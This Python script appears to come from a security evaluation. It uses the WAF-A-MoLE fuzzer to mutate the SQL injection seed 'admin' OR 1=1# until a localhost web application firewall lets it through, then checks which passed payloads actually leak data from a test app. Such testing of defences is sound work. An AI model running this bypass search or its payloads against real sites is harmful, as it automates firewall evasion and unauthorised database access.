import argparse, hashlib, json, os, random, sys, uuid
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import quote
from urllib.request import ProxyHandler, Request, build_opener
from urllib.error import HTTPError

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
from wafamole.payloadfuzzer.sqlfuzzer import SqlFuzzer

OPENER = build_opener(ProxyHandler({}))
SEED = "admin' OR 1=1#"


def fetch(url):
    headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
               "Accept": "application/json"}
    try:
        with OPENER.open(Request(url, headers=headers), timeout=10) as response:
            return response.status, response.read().decode("utf-8", errors="replace")
    except HTTPError as error:
        return error.code, error.read().decode("utf-8", errors="replace")
    except Exception as exc:
        return None, type(exc).__name__


def waf_score(payload, port):
    status, _ = fetch(f"http://127.0.0.1:{port}/product?id=" + quote(payload, safe=""))
    return (1.0 if status == 403 else 0.0 if status == 200 else 0.5), status


def app_effect(payload, port):
    status, body = fetch(f"http://127.0.0.1:{port}/product?id=" + quote(payload, safe=""))
    if status != 200:
        return False, status, body
    try:
        effect = any(row.get("id") == 2 for row in json.loads(body).get("rows", []))
    except Exception:
        effect = False
    return effect, status, body


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--pl", type=int, required=True, choices=(1, 2, 3))
    parser.add_argument("--waf-port", type=int, required=True)
    parser.add_argument("--app-port", type=int, required=True)
    parser.add_argument("--rounds", type=int, default=30)
    parser.add_argument("--size", type=int, default=10)
    parser.add_argument("--seed", default=SEED)
    parser.add_argument("--out", required=True)
    args = parser.parse_args()

    random.seed(20261203 + args.pl)
    run_id = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ") + "-" + uuid.uuid4().hex[:8]
    out = Path(args.out) / run_id / f"pl{args.pl}"
    out.mkdir(parents=True, exist_ok=True)

    seen = {}
    best_score, _ = waf_score(args.seed, args.waf_port)
    best_payload = args.seed
    seen[args.seed] = {"payload": args.seed, "score": best_score, "round": 0}
    rounds = args.rounds
    while rounds > 0 and best_score > 0:
        mutated = set()
        for _ in range(args.size * 2):
            candidate = SqlFuzzer(best_payload).fuzz()
            if isinstance(candidate, str):
                mutated.add(candidate)
            if len(mutated) >= args.size:
                break
        scored = []
        for payload in mutated:
            score, status = waf_score(payload, args.waf_port)
            seen[payload] = {"payload": payload, "score": score, "status": status,
                             "round": args.rounds - rounds + 1}
            scored.append((score, payload))
        if not scored:
            break
        candidate_score, candidate_payload = min(scored)
        if candidate_score < best_score:
            best_score, best_payload = candidate_score, candidate_payload
        rounds -= 1

    candidates = []
    for record in seen.values():
        if record["score"] > 0:
            continue
        effect, status, body = app_effect(record["payload"], args.app_port)
        candidates.append({**record, "waf_status": record.get("status"),
                           "app_status": status, "semantic_effect": effect,
                           "body_excerpt": body[:200]})
    true_bypasses = [c for c in candidates if c["semantic_effect"]]
    result = {
        "run_id": run_id, "tool": "WAF-A-MoLE AvalZ/WAF-A-MoLE SqlFuzzer",
        "pl": args.pl, "waf_port": args.waf_port, "app_port": args.app_port,
        "seed": args.seed, "score_mapping": {"403": 1.0, "200": 0.0, "error": 0.5},
        "rounds": args.rounds, "size": args.size, "payloads_tested": len(seen),
        "best_score": best_score, "best_payload": best_payload,
        "allowed_payloads": len(candidates), "true_bypasses": len(true_bypasses),
        "candidates": candidates[:50], "true_bypass_payloads": [c["payload"] for c in true_bypasses],
        "note": "Corroboration only. Not merged into the frozen 37-case corpus.",
    }
    path = out / "results.json"
    path.write_text(json.dumps(result, indent=2, ensure_ascii=False), encoding="utf-8")
    result["sha256_results_json"] = hashlib.sha256(path.read_bytes()).hexdigest()
    (out / "summary.json").write_text(json.dumps(result, indent=2, ensure_ascii=False), encoding="utf-8")
    print(json.dumps({"pl": args.pl, "tested": len(seen), "allowed": len(candidates),
                      "true_bypasses": len(true_bypasses), "best": best_payload,
                      "evidence": str(path.resolve().relative_to(Path.cwd()))}, ensure_ascii=False))


if __name__ == "__main__":
    main()
